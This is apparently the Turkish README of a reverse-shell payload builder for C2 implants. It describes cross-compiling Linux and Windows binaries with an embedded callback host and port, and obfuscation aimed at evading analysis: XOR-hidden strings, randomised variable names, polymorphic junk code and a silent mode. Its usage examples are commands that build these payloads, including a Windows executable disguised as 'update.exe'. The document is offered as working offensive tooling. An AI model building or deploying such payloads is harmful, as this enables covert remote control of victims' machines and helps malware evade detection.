# 🛠️ Rric00 Payload Generator (Single-Source Builder)

Rric00 Ters Kabuk (Reverse Shell) için otomatik C kaynak kodu konfigürasyon,
gizleme (obfuscation) ve çapraz derleme (cross-compilation) aracıdır.

---

## 📌 Nedir ve Ne Yapar?

Rric00 Payload Generator (`builder.py`), C2 implantlarının otomatik olarak derlenmesini, ağ/sunucu konfigürasyonlarının enjekte edilmesini ve analiz engelleyici (obfuscation) tekniklerin uygulanmasını sağlayan bir Python aracıdır.

- **Tek Kaynak (Single Source of Truth):** Orijinal C kaynak kodlarını (`src/main_client.c`, `src/client/client.c`, `src/common/*.c`) kopyalamadan veya çoğaltmadan C preprocessor (`-D`) makroları ile derler.
- **Çapraz Derleme (Cross-Compilation):** Linux için native `gcc` ve Windows için `x86_64-w64-mingw32-gcc` kullanarak hem Linux ELF hem de Windows PE `.exe` çalıştırılabilirleri üretir.
- **Esnek Ağ Konfigürasyonu:** `LHOST` (IP/Domain) ve `LPORT` parametrelerini doğrulayarak payload'a gömer.
- **Güvenlik ve Gizleme:** Sessiz mod (`SILENT_MODE`), AES-256 şifreleme, sembol strip, değişken isim randomizasyonu ve polimorfik junk kod enjeksiyonunu destekler.
- **İnteraktif & CLI Arayüzü:** Rich TUI menü sihirbazı veya otomasyon uyumlu komut satırı bayrakları ile kullanılabilir.

---

## 🏛️ Mimari: Tek Kaynak (Single Source of Truth)

Bu generator, C kodlarını ayrı klasörlere kopyalamaz (kod tekrarı / duplication yapmaz).
Doğrudan ana projedeki orijinal C kodlarını girdi olarak kullanır.

Operatörün belirlediği `LHOST`, `LPORT`, `SILENT_MODE`, `ENABLE_CRYPTO` gibi değerler, C önişlemcisine
(Preprocessor) `-D` bayrakları aracılığıyla derleme anında doğrudan enjekte edilir:
```bash
gcc -Wall -Wextra -Iinclude -O2 -s -DDEFAULT_HOST="192.168.1.50" -DDEFAULT_PORT=4444 -DSILENT_MODE ...
```

---

## 💻 Gereksinimler

- **Python:** Python 3.8 veya üzeri
- **C Derleyicileri:**
  - **Linux Derleme:** `gcc`, `strip`, `make`
  - **Windows Derleme (Cross-Compile):** `x86_64-w64-mingw32-gcc` (MinGW-w64)
- **Sistem Kütüphaneleri:**
  - `libssl-dev` (OpenSSL development headers)
  - `zlib1g-dev` (Zlib compression library)

---

## 🚀 Kurulum Talimatları

1. Gerekli Python paketlerini yükleyin:
   ```bash
   cd generator
   pip install -r requirements.txt
   ```

2. Gerekli sistem bağımlılıklarını ve derleyicileri yükleyin (Ubuntu/Debian):
   ```bash
   sudo apt update
   sudo apt install -y gcc gcc-mingw-w64 make libssl-dev zlib1g-dev
   ```

---

## 📁 Dizin Yapısı

```text
generator/
├── builder.py              # Ana giriş noktası ve CLI arayüzü
├── core/
│   ├── __init__.py         # Core alt paket tanımlayıcısı
│   ├── compiler.py         # gcc ve mingw derleme işlemleri (Single-Source)
│   ├── config_patcher.py   # -D makro bayrakları oluşturucu & girdi doğrulayıcı
│   └── obfuscator.py       # XOR dizgi gizleme ve C dizi üreteci
├── output/
│   └── .gitkeep            # Üretilen payload'ların konumu (gitignore korumalı)
├── requirements.txt        # Python bağımlılıkları (rich, colorama)
└── README.md               # Bu dokümantasyon
```

---

## 💡 Kullanım Örnekleri

### 1. Komut Satırı (CLI) Modu

```bash
# Standart Linux sessiz mod (OPSEC) payload üretimi
python3 builder.py --lhost 192.168.1.50 --lport 4444 --os linux

# Değişken randomizasyonu ve polimorfik junk kod ile gizlenmiş Linux payload
python3 builder.py --lhost 10.0.0.5 --lport 4444 --os linux --randomize-vars --junk-code --junk-count 20

# Debug / Test amaçlı logları açık Linux payload üretimi
python3 builder.py --lhost 127.0.0.1 --lport 5099 --no-silent --crypto

# Windows için MinGW ile cross-compile .exe üretimi
python3 builder.py --lhost 10.0.0.5 --lport 8080 --os windows --output output/update.exe

# Yardım menüsü ve tüm bayraklar
python3 builder.py --help
```

### 2. İnteraktif Menü Modu (Rich TUI & Wizard)

```bash
python3 builder.py --interactive
# veya
python3 builder.py -i
```

İnteraktif modda:
- 🎨 Çift kenarlıklı stilize ASCII afiş
- 📋 Menüden platform seçimi (Linux ELF / Windows EXE)
- 🧙 Adım adım girdi alma sihirbazı (LHOST, LPORT, Feature Flags)
- 📊 `rich.Table` ile derleme öncesi görsel yapılandırma özeti ve operatör onayı
- ⏳ 5 adımlı canlı ilerleme çubuğu (`rich.progress.Progress`)
- 🛡️ Değişken isim randomizasyonu ve junk code enjeksiyonu entegrasyonu

